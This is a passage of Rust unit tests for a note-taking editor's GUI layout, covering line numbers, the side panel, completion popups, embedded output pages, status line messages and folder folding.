        ui.wait_for_pictures(wait);
        let found = ui.take_written();
        assert_eq!(
            found,
            Some(("paper.typ".to_owned(), text.find("Hello").unwrap()))
        );
        assert_eq!(ui.take_written(), None, "it is taken once");
        let (page, across, down) = on_page(&ui, &editor, first.x + 6.0, first.y + 6.0);
        ui.find_written(page, across, down);
        ui.wait_for_pictures(wait);
        assert_eq!(ui.take_written(), None);

        ui.preview_scroll = 880.0;
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
        assert_eq!(ui.preview_scroll, 880.0);
        let page = shown(&ui, 1);
        let (x, y) = (
            page.x + (second.x_pt + 0.5) * per_pt,
            page.y + (second.y_pt - 2.0) * per_pt,
        );
        assert!(y - ui.tab_bar_height < 60.0, "near the top: {y}");
        let (page, across, down) = on_page(&ui, &editor, x, y);
        assert_eq!(page, 1);
        ui.find_written(page, across, down);
        ui.wait_for_pictures(wait);
        let (_, byte) = ui.take_written().expect("found");
        assert_eq!(byte, text.find("Second").unwrap());
        // The pages follow a cursor that moves by itself, so `hold_preview`
        // keeps the clicked text in place.
        editor.set_cursor(byte);
        ui.hold_preview(editor.cursor());
        ui.layout_complete(&mut fonts, &mut view_of("paper.typ", &mut editor, &mut top));
        assert_eq!(editor.line_col().0, 4);
        assert_eq!(ui.preview_scroll, 880.0, "the pages stayed");
        place_of(&mut ui, &mut fonts, &mut editor, "ggw");
        assert_eq!(ui.preview_scroll, 0.0);
        place_of(&mut ui, &mut fonts, &mut editor, "G");
        assert!(
            ui.preview_scroll > 400.0 && ui.preview_scroll != 880.0,
            "{}",
            ui.preview_scroll
        );
    }

    #[test]
    fn lines_are_numbered_down_the_side() {
        let mut fonts = fonts();
        let mut editor = editor_with("one\ntwo\n$$\nx\n$$\nsix\nseven\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        let without = ui.pane.body_left;
        assert!(ui.pane.gutter.is_empty());

        let mut numbered = View {
            numbers: Numbers::On,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut numbered);
        assert!(ui.pane.body_left >= without, "the text makes room");
        // The math block is one picture, so its other lines have no number.
        let shown = |ui: &Ui| -> Vec<String> {
            ui.pane
                .gutter
                .iter()
                .map(|(buffer, ..)| buffer.lines[0].text().to_owned())
                .collect()
        };
        assert_eq!(shown(&ui), ["1", "2", "3", "6", "7"]);
        for (_, left_of, _) in &ui.pane.gutter {
            assert!(*left_of > 1.0 && *left_of < ui.pane.body_left);
        }
        let first_row = ui.pane.body.layout_runs().next().unwrap();
        assert!((ui.pane.gutter[0].2 - first_row.line_top).abs() < first_row.line_height);

        let panel = Panel::default();
        let before = ui.pane.body_left;
        let mut beside = View {
            panel: Some(&panel),
            numbers: Numbers::On,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut beside);
        assert!(ui.pane.body_left > before);
        let scene = ui.scene();
        let texts = &scene.layers[0].texts;
        let numbers: Vec<&TextBlock> = texts
            .iter()
            .filter(|block| block.x < ui.pane.body_left && block.x >= ui.side_width)
            .collect();
        assert!(
            numbers.len() >= 5,
            "every number is between the panel and the text"
        );
        drop(scene);

        editor.feed("5j");
        let mut relative = View {
            numbers: Numbers::Relative,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut relative);
        assert_eq!(shown(&ui), ["5", "4", "3", "6", "1"]);
    }

    #[test]
    fn a_picture_in_the_vault_is_drawn_in_the_note() {
        let vault = std::env::temp_dir().join(format!("folio-gui-test-{}", std::process::id()));
        std::fs::create_dir_all(vault.join("assets")).unwrap();
        let file = std::fs::File::create(vault.join("assets/dot.png")).unwrap();
        let mut encoder = png::Encoder::new(file, 24, 12);
        encoder.set_color(png::ColorType::Rgba);
        encoder.set_depth(png::BitDepth::Eight);
        let mut writer = encoder.write_header().unwrap();
        writer
            .write_image_data(&[90u8, 160, 240, 255].repeat(24 * 12))
            .unwrap();
        writer.finish().unwrap();

        let mut fonts = fonts();
        let mut ui = Ui::new(
            &mut fonts,
            Renderer::new(Some(&vault), || {}),
            900,
            400,
            1.0,
        );
        let mut editor =
            editor_with("top\n\n![a dot](../assets/dot.png)\n\n![gone](../assets/none.png)\n");
        let mut top = 0;
        ui.layout_complete(
            &mut fonts,
            &mut view_of("notes/a.md", &mut editor, &mut top),
        );
        std::fs::remove_dir_all(&vault).ok();

        assert_eq!(ui.images.len(), 1);
        let image = &ui.images[0];
        assert_eq!((image.picture.width, image.picture.height), (24, 12));
        assert_eq!(image.x, ui.pane.body_left);
        assert_eq!(ui.pane.lines[4].text, "![gone](../assets/none.png)");
    }

    #[test]
    fn suggestions_are_listed_under_what_is_being_typed() {
        let mut fonts = fonts();
        let mut editor = editor_with("top\n\nso $x = \\fr\n");
        editor.feed("2jA");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        let suggestion = |label: &str| folio_app::assist::commands(label);
        let completion = Completion {
            items: suggestion("fr"),
            selected: 0,
            line: 2,
            start: 8,
        };
        assert_eq!(completion.items[0].label, "\\frac");

        let mut typing = View {
            completion: Some(&completion),
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut typing);
        assert_eq!(ui.float_text.len(), 1, "the list");
        let (_, placed) = &ui.float_text[0];
        let row = ui
            .pane
            .body
            .layout_runs()
            .find(|run| run.line_i == 2)
            .unwrap();
        assert!(
            placed.y >= ui.body_top + row.line_top + row.line_height,
            "under the line"
        );
        assert!(
            placed.x > ui.pane.body_left,
            "and under where the command starts"
        );

        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(ui.float_text.is_empty());
    }

    fn find(ui: &Ui, rope: &Rope, wanted: &Target) -> Option<(f32, f32)> {
        let targets = ui.overlay_targets.iter().chain(&ui.chrome_targets);
        let middles =
            targets.map(|(rect, _)| ((rect[0] + rect[2]) / 2.0, (rect[1] + rect[3]) / 2.0));
        middles
            .into_iter()
            .find(|(x, y)| ui.hit(*x, *y, rope).as_ref() == Some(wanted))
    }

    #[test]
    fn the_side_panel_can_be_clicked_and_scrolled() {
        let mut fonts = fonts();
        let mut editor = editor_with("# One\n\ntext #idea\n\n## Two\n\nmore\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 1000, 420, 1.0);
        let outline = folio_core::structure::headings(&editor.text(), false);
        let labels = vec!["idea".to_owned()];
        let panel = Panel::default();
        let mut beside = View {
            panel: Some(&panel),
            outline: &outline,
            labels: &labels,
            tabs: vec!["a".to_owned(), "b".to_owned()],
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut beside);
        let rope = editor.rope().clone();

        for wanted in [
            Target::Command(Command::NewNote),
            Target::Command(Command::ManageNotes),
            Target::Command(Command::Settings),
            Target::Heading(4),
            Target::Label("idea".to_owned()),
            Target::Tab(1),
            Target::Menu,
        ] {
            let at = find(&ui, &rope, &wanted)
                .unwrap_or_else(|| panic!("nowhere to click for {wanted:?}"));
            assert!(at.0 >= 0.0 && at.1 >= 0.0 && at.1 < 420.0);
        }
        let heading = find(&ui, &rope, &Target::Heading(4)).unwrap();
        assert!(heading.0 < ui.side_width);
        assert!(matches!(
            ui.hit(ui.pane.body_left + 4.0, ui.body_top + 4.0, &rope),
            Some(Target::Text(_))
        ));
        assert_eq!(ui.hit(4.0, ui.side_list_top + 4.0, &rope), None);

        ui.scroll_side(1000.0);
        let mut again = View {
            panel: Some(&panel),
            outline: &outline,
            labels: &labels,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut again);
        assert_eq!(
            ui.side_scroll, 0.0,
            "it all fits, so there is nowhere to scroll to"
        );
        ui.resize(1000, 160, 1.0);
        ui.scroll_side(3.0);
        let mut short = View {
            panel: Some(&panel),
            outline: &outline,
            labels: &labels,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut short);
        assert!(ui.side_scroll > 0.0);
    }

    #[test]
    fn the_note_can_be_set_in_another_size_and_typeface() {
        let mut fonts = fonts();
        let mut editor = editor_with("# Title\n\nsome words here\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        let width = |ui: &Ui| {
            ui.pane
                .body
                .layout_runs()
                .find(|run| run.line_i == 2)
                .unwrap()
                .line_w
        };
        let (before, line) = (width(&ui), ui.line_px());

        let mut larger = View {
            font_size: 20.0,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut larger);
        assert!(
            width(&ui) > before * 1.25 && ui.line_px() > line,
            "larger text is wider and taller"
        );
        assert!(
            (ui.advance_em - ADVANCE_EM).abs() < 0.01,
            "the width of a space was measured"
        );

        let mut other = View {
            font: "No Such Typeface",
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut other);
        assert!(width(&ui) > 0.0);
    }

    #[test]
    fn a_selection_made_with_the_mouse_is_found_from_where_the_pointer_is() {
        let mut fonts = fonts();
        let text = "first line of words\nsecond **bold** line\nthird\n";
        let mut editor = editor_with(text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));

        // The "b" of bold is at column 7 on screen and column 9 in the source.
        let run = ui
            .pane
            .body
            .layout_runs()
            .find(|run| run.line_i == 1)
            .unwrap();
        let glyph = &run.glyphs[7];
        let at = (
            ui.pane.body_left + glyph.x + 1.0,
            ui.body_top + run.line_top + run.line_height / 2.0,
        );
        assert_eq!(
            ui.hit_text(at.0, at.1, editor.rope()),
            Some(text.find("bold").unwrap())
        );

        assert_eq!(
            ui.hit_text(-50.0, at.1, editor.rope()),
            Some(text.find("second").unwrap())
        );
        assert_eq!(
            ui.hit_text(5000.0, ui.body_top + 2.0, editor.rope()),
            Some(text.find('\n').unwrap())
        );
        assert_eq!(
            ui.hit_text(at.0, -100.0, editor.rope()).map(|pos| pos < 19),
            Some(true)
        );
        assert!(ui.hit_text(at.0, 5000.0, editor.rope()).unwrap() >= text.find("third").unwrap());

        editor.select(0, text.find("bold").unwrap());
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(ui.pane.lines[0].text, "first line of words");
        assert_eq!(
            ui.pane.lines[1].text, "second **bold** line",
            "the cursor is on this one"
        );
    }

    fn numbers_shown(ui: &Ui) -> Vec<String> {
        let numbers = ui.pane.gutter.iter();
        numbers
            .map(|(buffer, ..)| buffer.lines[0].text().to_owned())
            .collect()
    }

    #[test]
    fn what_code_printed_is_shown_under_its_block_without_being_a_line_of_the_note() {
        let mut fonts = fonts();
        let text = "```python nosave\nprint('one')\n```\nafter\n";
        let mut editor = editor_with(text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        let outputs = [Output {
            after: 2,
            text: "one\n\ntwo".to_owned(),
            pictures: Vec::new(),
            page: None,
        }];
        let mut shown = View {
            outputs: &outputs,
            outputs_version: 1,
            numbers: Numbers::On,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut shown);

        assert_eq!(ui.pane.extras, [3, 4, 5]);
        let printed: Vec<&str> = ui.pane.lines[3..6]
            .iter()
            .map(|line| line.text.as_str())
            .collect();
        assert_eq!(printed, ["one", " ", "two"]);
        assert!(
            ui.pane.lines[3..6]
                .iter()
                .all(|line| line.kind == LineKind::Printed)
        );
        assert_eq!(ui.pane.lines[6].text, "after");
        assert_eq!(
            (ui.line_of(2), ui.line_of(4), ui.line_of(6)),
            (Some(2), None, Some(3))
        );
        assert_eq!((ui.row_of(2), ui.row_of(3)), (Some(2), Some(6)));
        assert_eq!(numbers_shown(&ui), ["1", "2", "3", "4"]);

        let row = |ui: &Ui, row: usize| {
            let run = ui
                .pane
                .body
                .layout_runs()
                .find(|run| run.line_i == row)
                .unwrap();
            ui.body_top + run.line_top + run.line_height / 2.0
        };
        let fence = text.rfind("```").unwrap();
        assert_eq!(
            ui.hit(ui.pane.body_left + 4.0, row(&ui, 4), editor.rope()),
            Some(Target::Text(fence))
        );
        assert_eq!(
            ui.hit(ui.pane.body_left + 4.0, row(&ui, 6), editor.rope()),
            Some(Target::Text(text.find("after").unwrap()))
        );
        editor.feed("2jj");
        let mut shown = View {
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut shown);
        let caret = ui.caret(ui.row_of(3).unwrap(), 0).unwrap();
        let y = ui.body_top + caret.top + caret.height / 2.0;
        assert!(
            (y - row(&ui, 6)).abs() < 1.0,
            "the cursor is on its own line"
        );

        let long = [Output {
            after: 2,
            text: (1..=40).map(|n| format!("line {n}\n")).collect(),
            pictures: Vec::new(),
            page: None,
        }];
        let mut cut = View {
            outputs: &long,
            outputs_version: 2,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut cut);
        assert_eq!(ui.pane.extras.len(), Output::PREVIEW_ROWS);
        let last = &ui.pane.lines[*ui.pane.extras.last().unwrap()].text;
        assert!(last.contains("25 more lines"), "{last}");

        // Reset `top`: the long output moved the first line above the window.
        top = 0;
        let mut plain = View {
            outputs_version: 3,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut plain);
        assert!(ui.pane.extras.is_empty());
        assert_eq!(ui.line_of(3), Some(3));
    }

    #[test]
    fn what_is_shown_and_the_room_for_a_piece_keep_out_of_each_others_way() {
        let mut fonts = fonts();
        let mut editor = editor_with("so $x^2$ here\n```python\n1\n```\nend\n");
        editor.feed("f$l");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        let outputs = [Output {
            after: 3,
            text: "1".to_owned(),
            pictures: Vec::new(),
            page: None,
        }];
        let mut both = View {
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut both);
        assert_eq!(ui.pane.extras, [1, 5]);
        assert_eq!(ui.pane.room.as_ref().map(|room| room.row), Some(1));
        assert_eq!(ui.pane.lines[5].text, "1");
        assert_eq!(
            (ui.row_of(0), ui.row_of(1), ui.row_of(4)),
            (Some(0), Some(2), Some(6))
        );
        assert_eq!(
            (ui.line_of(1), ui.line_of(5), ui.line_of(6)),
            (None, None, Some(4))
        );
        assert_eq!(
            ui.line_row(5),
            Some(4),
            "the output belongs to the fence above it"
        );
    }

    fn paged(after: usize, text: &str) -> [Output; 1] {
        [Output {
            after,
            text: text.to_owned(),
            pictures: Vec::new(),
            page: Some(("assets/run-1.html".to_owned(), 1)),
        }]
    }

    #[test]
    fn a_page_of_output_has_a_room_under_its_block_and_the_layout_says_where() {
        let mut fonts = fonts();
        let mut editor = editor_with("```python\ntable\n```\nafter\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        let outputs = paged(2, "a table");
        let mut shown = View {
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut shown);

        assert_eq!(ui.pane.extras, [3, 4]);
        assert_eq!(ui.pane.lines[3].text, "a table");
        assert_eq!(ui.pane.pages, [(4, "assets/run-1.html".to_owned(), 1)]);
        assert_eq!(ui.pane.lines[5].text, "after");
        let frame = ui.pages().clone();
        assert_eq!(frame.notes, ["a.md"]);
        let page = ("a.md".to_owned(), "assets/run-1.html".to_owned());
        assert_eq!(frame.pages, [page]);
        assert!(!frame.covered && frame.floats.is_empty());
        assert_eq!(frame.scale, 1.0);
        let [place] = frame.places.as_slice() else {
            panic!("not one room: {frame:?}")
        };
        assert_eq!(
            (place.note.as_str(), place.page.as_str(), place.run),
            ("a.md", "assets/run-1.html", 1)
        );
        assert_eq!((place.pane, place.keys, place.scrolls), (0, true, false));
        let tall = |place: &web::Place| place.room[3] - place.room[1];
        assert_eq!(place.room[0], ui.pane.body_left - 10.0);
        assert_eq!(place.room[2], ui.pane.body_left + ui.pane.text_width + 10.0);
        assert_eq!(tall(place), 4.0 * ui.line_px());
        assert_eq!(place.clip, ui.body_clip());
        let row = |ui: &Ui, row: usize| {
            let mut runs = ui.pane.body.layout_runs();
            let run = runs.find(|run| run.line_i == row).unwrap();
            let top = ui.text_top() + run.line_top;
            (top, top + run.line_height)
        };
        assert!(row(&ui, 3).1 <= place.room[1] && place.room[3] <= row(&ui, 5).0);
        assert!(web::seen(place).is_some_and(|at| at.whole));
        let marks = |ui: &Ui, place: &web::Place| {
            let quads = ui.quads.iter();
            let at = |quad: &&Quad| {
                quad.color == ui.theme.code_background
                    && (quad.x, quad.y) == (place.room[0], place.room[1])
                    && quad.h == place.room[3] - place.room[1]
            };
            quads.filter(at).count()
        };
        assert_eq!(marks(&ui, place), 1);

        assert!(ui.set_page_height("assets/run-1.html", 0, 206.0));
        assert!(!ui.set_page_height("assets/run-1.html", 0, 206.0));
        let mut shown = View {
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut shown);
        let place = &ui.pages().places[0];
        assert_eq!((tall(place), place.scrolls), (206.0, false));
        ui.set_page_height("assets/run-1.html", 0, 5000.0);
        let mut shown = View {
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut shown);
        let place = &ui.pages().places[0];
        assert_eq!(tall(place), (ui.body_height * 0.6).round());
        assert!(place.scrolls);

        let room = place.room;
        let menu = Overlay::Menu(Menu::new());
        let mut under = View {
            overlay: &menu,
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut under);
        assert!(ui.pages().covered);
        assert_eq!(ui.pages().places[0].room, room);

        let plain = [Output {
            page: None,
            ..outputs[0].clone()
        }];
        let mut shown = View {
            outputs: &plain,
            outputs_version: 2,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut shown);
        assert_eq!(ui.pane.extras, [3]);
        assert!(ui.pane.pages.is_empty() && ui.pages().places.is_empty());
        assert!(ui.pages().pages.is_empty());
    }

    #[test]
    fn the_room_of_a_page_moves_with_the_note_and_is_cut_at_the_top_of_its_pane() {
        let mut fonts = fonts();
        let lines: String = (1..=60).map(|n| format!("line {n}\n")).collect();
        let mut editor = editor_with(&format!("```python\ntable\n```\n{lines}"));
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        let outputs = paged(2, "");
        ui.set_page_height("assets/run-1.html", 0, 200.0);
        let mut turn = |ui: &mut Ui, lines: isize| {
            let mut shown = View {
                outputs: &outputs,
                outputs_version: 1,
                ..view(&mut editor, &mut top, true)
            };
            ui.scroll_lines(&mut fonts, &mut shown, lines);
        };
        turn(&mut ui, 0);
        let before = ui.pages().places[0].room;
        assert_eq!(before[3] - before[1], 200.0);

        turn(&mut ui, 2);
        let after = ui.pages().places[0].room;
        assert_eq!(before[1] - after[1], 2.0 * ui.line_px());
        assert_eq!(before[3] - after[3], 2.0 * ui.line_px());
        turn(&mut ui, 5);
        let place = &ui.pages().places[0];
        assert!(place.room[1] < place.clip[1] && place.room[3] > place.clip[1]);
        let at = web::seen(place).expect("some of it is in view");
        assert_eq!(at.y as f32, place.clip[1]);
        assert_eq!(at.cut, place.clip[1] - place.room[1].round());
        assert_eq!(at.height as f32, place.room[3].round() - place.clip[1]);
        assert!(!at.whole);
        turn(&mut ui, 20);
        assert!(ui.pages().places.is_empty());
        assert_eq!(ui.pages().pages.len(), 1);
        turn(&mut ui, -40);
        assert_eq!(ui.pages().places[0].room, before);
    }

    #[test]
    fn a_page_in_a_note_that_both_panes_show_has_a_room_in_each() {
        let mut fonts = fonts();
        let mut one = editor_with("```python\ntable\n```\nafter\n");
        let (mut top, mut other_top) = (0, 0);
        let mut ui = window(&mut fonts, 1201, 500, 1.0);
        let outputs = paged(2, "");
        let mut aside = one.aside();
        for left in [false, true] {
            let shown = View {
                outputs: &outputs,
                outputs_version: 1,
                ..view(&mut one, &mut top, true)
            };
            let mut split = beside(
                shown,
                (0, "a.md"),
                Beside::Same(&mut aside),
                &mut other_top,
                left,
            );
            if let Some(other) = split.other.as_mut() {
                (other.outputs, other.outputs_version) = (&outputs, 1);
            }
            ui.layout(&mut fonts, &mut split);
            // The other pane is laid out first, so its room comes first in
            // `places`.
            let places = &ui.pages().places;
            let [theirs, mine] = places.as_slice() else {
                panic!("not two rooms: {places:?}")
            };
            assert!(mine.keys && !theirs.keys);
            assert_eq!(
                (mine.pane, theirs.pane),
                (usize::from(left), usize::from(!left))
            );
            for place in [theirs, mine] {
                assert!(place.clip[0] <= place.room[0] && place.room[2] <= place.clip[2]);
                assert!(web::seen(place).is_some());
            }
            let (left_pane, right_pane) = match left {
                true => (theirs, mine),
                false => (mine, theirs),
            };
            assert!(left_pane.clip[2] < right_pane.clip[0]);
        }
        // Page height is per pane: the same page at another pane width can have
        // another height.
        ui.set_page_height("assets/run-1.html", 1, 200.0);
        let shown = View {
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut one, &mut top, true)
        };
        let mut split = beside(
            shown,
            (0, "a.md"),
            Beside::Same(&mut aside),
            &mut other_top,
            true,
        );
        if let Some(other) = split.other.as_mut() {
            (other.outputs, other.outputs_version) = (&outputs, 1);
        }
        ui.layout(&mut fonts, &mut split);
        let tall = |pane: usize| {
            let mut places = ui.pages().places.iter();
            let place = places.find(|place| place.pane == pane).unwrap();
            place.room[3] - place.room[1]
        };
        assert_eq!((tall(0), tall(1)), (4.0 * ui.line_px(), 200.0));
    }

    #[test]
    fn what_floats_over_the_note_is_said_so_that_no_page_is_shown_under_it() {
        let mut fonts = fonts();
        let mut editor = editor_with("so $x = \\s\n```python\n```\nafter\n");
        editor.feed("A");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        let outputs = paged(2, "");
        let completion = Completion {
            items: folio_app::assist::commands("s"),
            selected: 0,
            line: 0,
            start: 8,
        };
        assert!(completion.items.len() > 4, "enough to reach the page");
        let open = ["a.md".to_owned()];
        let mut typing = View {
            completion: Some(&completion),
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut typing);
        assert!(!ui.pages().floats.is_empty());
        assert_eq!(ui.pages().places.len(), 1);
        assert_eq!(web::plan(&[], ui.pages(), &open, web::MOST), []);
        let mut plain = View {
            outputs: &outputs,
            outputs_version: 1,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut plain);
        assert!(ui.pages().floats.is_empty());
        let steps = web::plan(&[], ui.pages(), &open, web::MOST);
        assert!(
            matches!(steps[..], [web::Step::Make { place: 0, .. }]),
            "{steps:?}"
        );
    }

    #[test]
    fn the_status_line_says_when_a_page_of_output_has_the_keys() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        let mut shown = View {
            in_output: true,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut shown);
        assert!(ui.status_left.lines[0].text().contains("OUTPUT"));
        assert!(ui.typing_at().is_none());
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(ui.status_left.lines[0].text().contains("NORMAL"));
        assert!(ui.typing_at().is_some());
    }

    #[test]
    fn the_status_line_marks_a_note_that_has_not_been_written() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        let mut shown = View {
            unsaved: true,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut shown);
        assert!(ui.status_left.lines[0].text().ends_with(" [+]"));
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(!ui.status_left.lines[0].text().contains("[+]"));
    }

    #[test]
    fn what_is_wrong_is_marked_where_it_is_and_said_where_the_cursor_is() {
        let mut fonts = fonts();
        let text = "```python\nprint(undefined)\nfor x in y\n```\n\nsee $x^$ here\n";
        let mut editor = editor_with(text);
        editor.feed("j");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        let marks = |ui: &Ui, color: Rgba| -> Vec<(f32, f32, f32)> {
            let quads = ui.quads.iter().filter(|quad| quad.color == color);
            quads.map(|quad| (quad.x, quad.y, quad.w)).collect()
        };
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(marks(&ui, ui.theme.warning).is_empty());
        let broken = marks(&ui, ui.theme.error);
        assert_eq!(broken.len(), 1, "the math that cannot be typeset");
        let math_row = ui
            .pane
            .body
            .layout_runs()
            .find(|run| run.line_i == 5)
            .unwrap();
        assert!(broken[0].1 > ui.body_top + math_row.line_top);

        let problems = [
            Problem {
                line: 1,
                columns: 6..15,
                message: "'undefined' is not defined anywhere in this note".to_owned(),
                warning: true,
            },
            Problem {
                line: 2,
                columns: 9..10,
                message: "expected ':'".to_owned(),
                warning: false,
            },
        ];
        let mut checked = View {
            problems: &problems,
            problem: Some(problems[0].message.as_str()),
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut checked);
        let cell = ADVANCE_EM * ui.font_px();
        let warned = marks(&ui, ui.theme.warning);
        assert_eq!(warned.len(), 1);
        assert!(
            (warned[0].0 - (ui.pane.body_left + 6.0 * cell)).abs() < 1.5,
            "{warned:?}"
        );
        assert!((warned[0].2 - 9.0 * cell).abs() < 1.5, "{warned:?}");
        let wrong = marks(&ui, ui.theme.error);
        assert_eq!(wrong.len(), 2);
        assert!(wrong[0].1 > warned[0].1, "a line further down");
        assert!(
            ui.status_left.lines[0]
                .text()
                .contains("is not defined anywhere"),
            "{}",
            ui.status_left.lines[0].text()
        );
        editor.feed(":nosuchcommand<CR>");
        let said = editor.message().map(str::to_owned);
        let mut both = View {
            problems: &problems,
            problem: Some(problems[0].message.as_str()),
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut both);
        if let Some(said) = said {
            assert!(ui.status_left.lines[0].text().contains(&said));
        }
    }

    #[test]
    fn folders_in_the_side_panel_open_out_and_close_up() {
        let mut fonts = fonts();
        let mut editor = editor_with("# Note\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 1000, 600, 1.0);
        let note = |path: &str| folio_core::NoteSummary {
            id: folio_core::DocId::generate(),
            path: folio_core::NotePath::parse(path).unwrap(),
            title: None,
            labels: Vec::new(),
        };
        let mut panel = Panel::default();
        panel.folders = ["ideas", "work", "work/old"].map(str::to_owned).to_vec();
        panel.notes = vec![
            note("a.md"),
            note("ideas/later.md"),
            note("work/old/done.md"),
            note("work/plan.md"),
        ];
        let listed = |ui: &Ui| -> Vec<String> {
            let rows = ui
                .side
                .lines
                .iter()
                .map(|line| line.text().trim_end().to_owned());
            let from = rows
                .clone()
                .position(|row| row.starts_with("ALL NOTES"))
                .unwrap();
            rows.skip(from + 1).collect()
        };
        let mut beside = View {
            panel: Some(&panel),
            path: "work/plan.md",
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut beside);
        assert_eq!(
            listed(&ui),
            [
                " \u{25be} ideas",
                "   later",
                " \u{25be} work",
                "   \u{25be} old",
                "     done",
                "   plan",
                " a"
            ]
        );
        let rope = editor.rope().clone();
        let folder = find(&ui, &rope, &Target::Folder("work".to_owned()));
        assert!(
            folder.is_some_and(|at| at.0 < ui.side_width),
            "a folder can be clicked"
        );
        assert!(find(&ui, &rope, &Target::Note("work/old/done.md".to_owned())).is_some());

        panel.folded = vec!["work".to_owned()];
        let mut closed = View {
            panel: Some(&panel),
            path: "work/plan.md",
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut closed);
        assert_eq!(
            listed(&ui),
            [" \u{25be} ideas", "   later", " \u{25b8} work  2", " a"]
        );
        assert!(find(&ui, &rope, &Target::Note("work/plan.md".to_owned())).is_none());
        assert!(find(&ui, &rope, &Target::Folder("work".to_owned())).is_some());
    }

    #[test]
    fn line_numbers_are_sized_with_the_text() {
        let mut fonts = fonts();
        let mut editor = editor_with("one\ntwo\nthree\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 400, 1.0);
        let mut size = |ui: &mut Ui, font_size: f32| {
            let mut numbered = View {
                numbers: Numbers::On,
                font_size,
                ..view(&mut editor, &mut top, true)
            };
            ui.layout_complete(&mut fonts, &mut numbered);
            let number = ui.pane.gutter[0].0.metrics().font_size;
            (
                number,
                ui.pane.body_left,
                ui.pane.gutter[1].2 - ui.pane.gutter[0].2,
            )
        };
        let (small, left, apart) = size(&mut ui, 15.0);
        let (large, left_large, apart_large) = size(&mut ui, 30.0);
        // Sizes round to a whole-pixel character width: text between pixels
        // looks soft.
        let cell = |size: f32| size * ADVANCE_EM;
        assert!((cell(small) - 8.0).abs() < 0.01, "{small}");
        assert!((cell(large) - 16.0).abs() < 0.01, "twice the text: {large}");
        assert!(apart_large > apart * 1.8, "and each beside its own line");
        assert!(left_large >= left, "with room made for them");
        let run = ui.pane.body.layout_runs().next().unwrap();
        let (_, _, down) = &ui.pane.gutter[0];
        assert!(*down >= run.line_top - 1.0 && *down < run.line_top + run.line_height);
    }

    #[test]
    fn text_is_set_on_whole_pixels_and_numbers_stay_in_line() {
        let mut fonts = fonts();
        let mut editor = editor_with("one\n\nthree\n\n\nsix\n");
        let mut top = 0;
        for (scale, font_size) in [(1.0, 15.0), (1.25, 15.0), (1.5, 13.0), (1.0, 18.0)] {
            let mut ui = window(&mut fonts, 900, 500, scale);
            let mut numbered = View {
